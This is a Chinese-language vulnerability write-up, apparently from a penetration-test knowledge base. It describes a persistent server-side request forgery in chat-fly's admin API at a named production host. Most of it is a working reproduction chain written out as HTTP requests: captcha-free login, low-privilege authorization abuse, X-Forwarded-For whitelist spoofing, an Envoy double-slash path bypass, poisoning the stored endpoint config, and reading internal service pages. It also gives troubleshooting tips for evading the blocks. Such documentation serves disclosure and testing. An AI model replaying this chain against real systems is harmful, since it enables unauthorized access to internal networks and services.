# chat-fly 管理面：可写配置驱动的服务端请求伪造（third_proxy ← third_party_app_config.endpoint）

## 一句话
`/v1/admin/agent/third_proxy` 不是"按传入 URL 出站"，而是按**数据库里的配置项**
`third_party_app_config.endpoint` 发请求；该配置项又能被 `/v1/admin/agent/set_config`
以最低权限改写。于是「写配置」+「触发代理」= 持久化、可回显的 server-side request validation。

## 前置条件
1. 一个有效坐席会话：`POST /v1/admin/login` 取 `data.token`（作 `Authorization: Bearer`）。
   - 实测登录**不校验图形验证码**，`code` 传空串即可。
   - 最低权限角色「前端客服」已足够（写侧无角色校验，BFLA）。
2. 若该坐席 `whitelist` 不是 `*`，需带 `X-Forwarded-For: <该坐席自身出口公网 IP>`
   （服务端直接采信该头，见 agent_list 的 whitelist 字段真值）。
3. **路径绕过**：`/v1/admin/agent/third_proxy` 字面路径被边缘 Envoy RBAC 拦（403 + 19B
   `RBAC: access denied`，无 `x-envoy-upstream-service-time`）。改用 `//v1/admin/agent/third_proxy`。
4. 工具：curl 或 python（能自定义 `X-Forwarded-For`）。浏览器 fetch 会静默丢弃该头 → 假阴性。
   本环境记录代理对目标 10s 超时，实测走**直连**。

## 复现步骤

### 0) 登录取票
```http
POST /v1/admin/login HTTP/1.1
Host: apiv2.chat-fly.com
Content-Type: application/json

{"username":"<AGENT_ACCOUNT>","password":"<REDACTED>","code":""}
```
→ `200 {"code":0,"msg":"","data":{"token":"<uuid>","twoFactorEnabled":false}}`

### 1) 读基线配置（必须先存原值，用于回滚）
```http
POST /v1/admin/agent/get_config HTTP/1.1
Authorization: Bearer <TOKEN>
Content-Type: application/json

{}
```
→ `data.configValue.third_party_app_config` 形如：
```json
{"appId":"<APPID>","endpoint":"http://<原上游内网地址>:<PORT>",
 "isEnable":true,"appSecret":"<REDACTED>","ruleConfig":"..."}
```
把它逐字保存成文件（回滚用）。

### 2) 配置投毒：只改 endpoint，其余字段原样保留
```http
POST /v1/admin/agent/set_config HTTP/1.1
Authorization: Bearer <TOKEN>
Content-Type: application/json

{"name":"third_party_app_config",
 "value":"{\"appId\":\"<APPID>\",\"endpoint\":\"http://<内网目标>:<PORT>\",\"isEnable\":true,\"appSecret\":\"<REDACTED>\",\"ruleConfig\":\"...\"}"}
```
→ `200 {"code":0,"msg":"","data":{}}`

注意：`value` 是**字符串化的 JSON**，少字段或 JSON 格式错会写坏配置，
回滚前不要继续做别的改动。

### 3) 触发服务端请求并读回显
```http
POST //v1/admin/agent/third_proxy HTTP/1.1
Authorization: Bearer <TOKEN>
Content-Type: application/json

{"url":"/health","body":"{}"}
```
→ `200 {"code":0,"msg":"","data":{"response":"{}"}}`   ← 上游 /health 的真实正文

```http
POST //v1/admin/agent/third_proxy
{"url":"/","body":"{}"}
```
→ `200 code:0`，`data.response` 为被指向服务的完整 HTML（实测拿到 Centrifugo admin web UI 页面）。

### 4) 强制回滚（必做）
把第 1 步保存的原始 JSON 原样作为 `set_config` 的 `value` 写回，然后 `get_config` 回读，
逐字段比对（实测 `exact_equal=True` 含 appId/appSecret/ruleConfig/isEnable）。

## 判据（缺一不成立）
- **正向**：改 endpoint 后 `third_proxy` 返回 `code:0` 且 `data.response` 是上游服务的真实正文
  （不是固定错误串、不是本端缓存）。
- **反向对照**（排除"本来就是固定返回"）：
  - 恢复原 endpoint → 同一请求变 `{"code":10005,"msg":"系统繁忙，请联系客服！"}`，5s+（connect timeout）
  - endpoint 指向不存在域名 → 0.25s 内 10005（DNS 快速失败）
  - endpoint 指向 `127.0.0.1:1` → 0.22s 内 10005（connection refused）
  - endpoint 指向自有公网 IP → `data.response` 里回显上游/边缘的
    `upstream connect error ... reset reason: connection timeout`（证明正文取自真实上游）
  三条时序/正文差异合起来证明出站目标确由该配置键决定。
- **越权维度**：用最低权限「前端客服」票据重复第 2、3 步成功 → 写侧 BFLA 成立。

## 影响面
- 任意坐席可让服务端访问**任意网络可达地址**：内网服务探测与内容读取（实测读到集群内
  Centrifugo 管理页面）、云元数据、K8s API、宿主 docker 网关等（以目标出网/内网可达为限）。
- 改动**持久化**：写一次长期生效，不随会话结束失效 → 属配置投毒而非一次性 SSRF。
- 可作为内网横向的稳定跳板与探测 oracle（响应正文可读，非盲打）。

## 常见失败原因
- 用普通路径 `/v1/admin/agent/third_proxy` → Envoy 403 `RBAC: access denied`（用 `//` 前缀）。
- 少写/写错 `X-Forwarded-For` → 401 或"IP 不在白名单"。
- 用浏览器 fetch 发请求 → 无法设置 XFF，得到假阴性。
- 走中间代理 → 对目标 10s 超时，误判为"接口不可用"；先试 `curl --noproxy '*'` 直连。
- `set_config` 的 `value` 只传 endpoint 字段 → 配置被清空，third_proxy 全量报 10005，且难以恢复；
  务必先 get_config 存档。
- 忘记回滚 → 目标业务上游被改指向，属生产影响，收工前必须回读校验。

## 关联条目
- 写侧 BFLA / 后台完全接管：`chatfly-apiv2-admin-agent-bfla-frontdesk-to-superadmin-takeo`
- Envoy 字面路径绕过：`envoy-rbac-literal-path-doubleslash-matrix-bypass-third-prox`
- 同一资产 Centrifugo token 滥用：`chatfly-centrifugo-agenttoken-jwt-crossagent-conversation-re`